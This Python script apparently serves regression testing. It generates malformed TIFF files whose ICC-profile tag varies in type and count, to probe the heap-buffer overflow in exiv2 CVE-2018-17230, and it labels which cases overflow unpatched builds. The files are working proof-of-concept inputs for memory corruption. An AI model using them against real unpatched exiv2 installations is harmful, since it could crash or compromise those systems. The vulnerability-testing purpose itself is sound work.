#!/usr/bin/env python3
"""Generate little-endian TIFF cases that probe the TiffImage::readMetadata
ICC-profile allocation invariant of exiv2.cve-2018-17230.

Usage: python3 iccprof_make_cases.py OUTDIR

Each case is a minimal TIFF holding one IFD0 entry: tag 0x8773
(Exif.Image.InterColorProfile) with a chosen TIFF type and element count,
plus count*typeSize bytes of value data so exiv2 reads the value as that
type.  TiffImage::readMetadata does `iccProfile_.alloc(pos->count())` then
`pos->copy(iccProfile_.pData_, bo)`; copy writes pos->size() =
pos->count() * pos->typeSize() bytes.  The invariant the reported overflow
breaks is: the buffer passed to copy (alloc(count) bytes on the base) must
be at least pos->size().  It breaks exactly when typeSize > 1 and count >=
1.  The cases vary the type (typeSize 1, 2, 4, 8) and the count (0, 1, 4,
25 = the PoC count) so the whole domain of the invariant is probed, not
just the PoC (rational, count 25).

Cases are grouped by expected behaviour and named <group>_n<idx>.tiff:
  guard  count 0 of any type        (alloc 0, copy 0: OK on both builds)
  ts1    typeSize 1, count >= 1      (alloc == size: OK on both builds)
  ts2    typeSize 2, count >= 1      (base overflow, OK after the patch)
  ts4    typeSize 4, count >= 1      (base overflow, OK after the patch)
  ts8    typeSize 8, count >= 1      (base overflow; the PoC is here)
OUTDIR/MANIFEST maps each case name to its type, typeSize and count.
"""
import struct
import sys
from pathlib import Path

# TIFF type id -> (name, typeSize)
TYPES = {
    1: ("byte", 1), 2: ("ascii", 1), 7: ("undefined", 1), 6: ("sbyte", 1),
    3: ("short", 2), 8: ("sshort", 2),
    4: ("long", 4), 9: ("slong", 4), 11: ("float", 4),
    5: ("rational", 8), 10: ("srational", 8), 12: ("double", 8),
}
COUNTS = [0, 1, 4, 25]


def make_tiff(type_id, count):
    ts = TYPES[type_id][1]
    data = bytes((i * 37 + 1) & 0xff for i in range(count * ts))
    ifd_off = 8
    data_off = ifd_off + 2 + 12 + 4
    valfield = data + b"\x00" * (4 - len(data)) if len(data) <= 4 else struct.pack("<I", data_off)
    hdr = b"II" + struct.pack("<H", 42) + struct.pack("<I", ifd_off)
    entry = struct.pack("<HHI", 0x8773, type_id, count) + valfield
    body = hdr + struct.pack("<H", 1) + entry + struct.pack("<I", 0)
    if len(data) > 4:
        body += data
    return body


def group_of(ts, count):
    if count == 0:
        return "guard"
    return f"ts{ts}"


def main():
    out = Path(sys.argv[1])
    out.mkdir(parents=True, exist_ok=True)
    counters = {}
    manifest = []
    for type_id, (name, ts) in TYPES.items():
        for c in COUNTS:
            g = group_of(ts, c)
            counters[g] = counters.get(g, 0) + 1
            case = f"{g}_n{counters[g]}"
            (out / f"{case}.tiff").write_bytes(make_tiff(type_id, c))
            manifest.append(f"{case}\ttype={type_id}({name})\ttypeSize={ts}\tcount={c}")
    (out / "MANIFEST").write_text("\n".join(manifest) + "\n")
    print(f"wrote {len(manifest)} cases to {out}")
    for g in ("guard", "ts1", "ts2", "ts4", "ts8"):
        print(f"  {g}: {counters.get(g, 0)}")


if __name__ == "__main__":
    main()
